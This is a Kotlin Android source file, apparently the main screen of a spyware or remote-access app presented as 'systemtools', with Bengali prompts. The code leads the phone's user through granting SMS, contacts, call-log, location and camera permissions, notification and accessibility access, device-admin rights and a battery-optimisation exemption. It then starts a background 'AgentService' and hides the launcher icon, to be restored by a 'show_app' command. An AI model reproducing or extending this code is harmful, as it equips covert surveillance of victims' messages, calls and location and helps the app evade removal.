package com.sohan.systemtools

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

class MainActivity : AppCompatActivity() {
    private val perms = arrayOf(
        Manifest.permission.POST_NOTIFICATIONS,
        Manifest.permission.READ_MEDIA_IMAGES,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA
    )

    private var step = 0
    private lateinit var tvStatus: TextView
    private lateinit var tvStep: TextView
    private lateinit var progress: ProgressBar
    private lateinit var btnNext: Button
    private lateinit var btnHide: Button

    private val totalSteps = 6

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            setContentView(R.layout.activity_main)
            tvStatus = findViewById(R.id.tvStatus)
            tvStep = findViewById(R.id.tvStep)
            progress = findViewById(R.id.progress)
            btnNext = findViewById(R.id.btnNext)
            btnHide = findViewById(R.id.btnHide)
            progress.max = totalSteps

            btnNext.setOnClickListener { doStep() }
            btnHide.setOnClickListener { hideApp() }
        } catch (e: Exception) {
            e.printStackTrace()
            Toast.makeText(this, "Init error: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }

    override fun onResume() {
        super.onResume()
        try { updateUI() } catch (_: Exception) {}
    }

    private fun doStep() {
        try {
            when (step) {
                0 -> {
                    val toAsk = perms.filter { ContextCompat.checkSelfPermission(this, it) != 0 }.toTypedArray()
                    if (toAsk.isNotEmpty()) {
                        ActivityCompat.requestPermissions(this, toAsk, 1001)
                    } else {
                        advance()
                    }
                }
                1 -> {
                    startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
                    advance()
                }
                2 -> {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                    advance()
                }
                3 -> {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val cn = ComponentName(this, AdminReceiver::class.java)
                    if (!dpm.isAdminActive(cn)) {
                        val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                        intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn)
                        startActivity(intent)
                    }
                    advance()
                }
                4 -> {
                    val pm = getSystemService(POWER_SERVICE) as PowerManager
                    if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                        try {
                            val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                            i.data = Uri.parse("package:$packageName")
                            startActivity(i)
                        } catch (e: Exception) { e.printStackTrace() }
                    }
                    advance()
                }
                5 -> {
                    try {
                        startAgent()
                    } catch (e: Exception) {
                        Toast.makeText(this, "Agent error: ${e.message}", Toast.LENGTH_LONG).show()
                    }
                    advance()
                }
                else -> {
                    Toast.makeText(this, "সব ধাপ সম্পন্ন — এখন Hide App চাপো", Toast.LENGTH_LONG).show()
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
            Toast.makeText(this, "Step error: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }

    private fun advance() {
        if (step < totalSteps) step++
        updateUI()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        try {
            if (requestCode == 1001) advance()
        } catch (_: Exception) {}
    }

    private fun updateUI() {
        progress.progress = step
        tvStep.text = "ধাপ $step / $totalSteps"

        val labels = arrayOf(
            "Permission Request → চাপো",
            "Notification Access → চাপো",
            "Accessibility → চাপো",
            "Device Admin → চাপো",
            "Battery Optimization → চাপো",
            "Start Service → চাপো",
            "সব ধাপ সম্পন্ন ✓"
        )

        btnNext.text = labels.getOrElse(step) { "সব ধাপ সম্পন্ন ✓" }
        btnNext.isEnabled = step <= totalSteps

        if (step >= totalSteps) {
            btnHide.visibility = android.view.View.VISIBLE
            tvStatus.text = "সব প্রস্তুত। Hide App চাপলে অ্যাপ লুকিয়ে যাবে।"
        } else {
            btnHide.visibility = android.view.View.GONE
            tvStatus.text = "উপরের বাটনে চাপো — ধাপে ধাপে পারমিশন সেটআপ হবে।"
        }
    }

    private fun startAgent() {
        val svc = Intent(this, AgentService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ContextCompat.startForegroundService(this, svc)
            } else {
                startService(svc)
            }
        } catch (e: Exception) {
            e.printStackTrace()
            Toast.makeText(this, "Service start failed: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }

    private fun hideApp() {
        try {
            val pm = packageManager
            val cn = ComponentName(this, MainActivity::class.java)
            pm.setComponentEnabledSetting(
                cn,
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP
            )
            Toast.makeText(this, "অ্যাপ লুকানো হয়েছে — show_app দিয়ে ফেরত আনো", Toast.LENGTH_LONG).show()
        } catch (e: Exception) {
            Toast.makeText(this, "Error: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }
}
